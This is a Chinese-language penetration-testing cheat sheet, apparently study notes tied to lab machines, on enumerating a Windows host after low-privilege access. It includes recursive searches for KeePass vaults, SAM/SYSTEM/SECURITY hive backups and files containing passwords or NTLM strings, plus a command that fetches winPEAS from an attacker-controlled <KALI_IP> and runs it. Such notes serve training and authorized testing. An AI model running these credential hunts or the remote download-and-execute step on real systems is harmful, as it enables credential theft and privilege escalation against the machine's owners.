# 💥 Windows 系統與敏感資訊列舉 (windows-enumeration)

本文件說明在 Windows 滲透測試與權限提升過程中，針對本機使用者、群組、網路、進程、修補程式及敏感檔案的常用列舉方法與指令。

---

## 🔍 漏洞成因與原理

在取得 Windows 系統的初始存取權限（低權限使用者）後，為進一步提升至高權限或橫向移動，必須對目標主機進行全面性的資訊收集。常見的攻擊向量包含：
- **敏感憑證遺留**：管理員於命令列、轉錄紀錄（Transcripts）或設定檔中以明文輸入帳密。
- **配置不當的群組與權限**：低權限使用者被意外加入特權群組（例如 `Backup Operators`、`Remote Management Users`）。
- **未修補之系統弱點**：透過 HotFix 補丁比對找出潛在漏洞。

---

## 🛠️ 常見利用與繞過技巧

### 1. 使用者與群組列舉
```cmd
:: 查詢目前使用者與完整權限/群組
whoami
whoami /groups /fo list
whoami /priv

:: 查詢特定帳戶詳情
net user <username>

:: 列出系統所有本機使用者
net user
powershell -c Get-LocalUser

:: 列出系統所有本機群組
net localgroup
powershell -c Get-LocalGroup

:: 查詢管理員群組成員
net localgroup Administrators
powershell -c Get-LocalGroupMember Administrators
```

### 2. 網路與系統資訊收集
```cmd
:: 系統詳細資訊（版本、架構）
systeminfo

:: 路由表與網路介面
route print

:: 網路連線與監聽 Port
netstat -ano
netstat -p tcp -no | findstr LISTENING

:: 查詢已安裝的安全性更新 (HotFix)
powershell -c "Get-CimInstance -Class win32_quickfixengineering | Where-Object { $_.Description -eq 'Security Update' }"
```

### 3. 已安裝應用程式與進程
```powershell
# 查詢 32 位元已安裝軟體
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | Select-Object DisplayName, InstallLocation

# 查詢 64 位元已安裝軟體
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | Select-Object DisplayName, InstallLocation

# 查詢執行中進程
Get-Process
```

### 4. 敏感檔案搜尋
```powershell
# 搜尋 KeePass 密碼庫
Get-ChildItem -Path C:\ -Filter *.kdbx -File -Recurse -ErrorAction SilentlyContinue

# 檔名包含 password / cred / secret
Get-ChildItem -Path C:\ -Recurse -File -ErrorAction SilentlyContinue | Where-Object {$_.Name -match "password|cred|secret"}

# 搜尋備份註冊表檔案 (SAM, SYSTEM, SECURITY)
Get-ChildItem C:\ -Recurse -File -Include SAM,SYSTEM,SECURITY,*.save -ErrorAction SilentlyContinue

# 檔案內容包含 password
Get-ChildItem C:\users -Recurse -File -ErrorAction SilentlyContinue | Select-String "password|ntlm"

# 搜尋特定應用程式目錄下的設定檔
Get-ChildItem -Path C:\xampp -Recurse -File -ErrorAction SilentlyContinue | Where-Object { $_.Name -match "pass|cred|secret|config" }
```

### 5. 切換使用者身分
```cmd
:: 透過 runas 切換使用者身分執行命令
runas /user:<domain>\<username> cmd
```

### 6. 自動化列舉工具
```cmd
:: 下載並執行 winPEAS 進行全面列舉
powershell -c "iwr 'http://<KALI_IP>:<PORT>/winpeas.exe' -o winpeas.exe"
winpeas.exe
```

---

# 實戰關聯
*   **靶機應用實例**：
    *   [[../Windows手法/Windows 列舉]]（在初始取得 `dave` 使用者權限後，透過完整使用者群組列舉、敏感檔案檢索與 PowerShell 歷史紀錄分析，發現儲存於 `C:\xampp` 的設定檔與轉錄日誌，進而取得更高權限憑證）。
    *   [[../Windows手法/Windows 提權]]（前置資訊收集階段應用）。
